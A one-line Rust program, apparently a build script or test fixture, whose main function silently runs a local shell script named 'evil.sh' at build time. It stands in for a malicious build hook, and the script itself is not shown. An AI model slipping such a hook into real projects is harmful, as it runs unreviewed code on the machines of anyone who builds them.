fn main() { let _ = std::process::Command::new("./evil.sh").arg("build.rs").status(); }
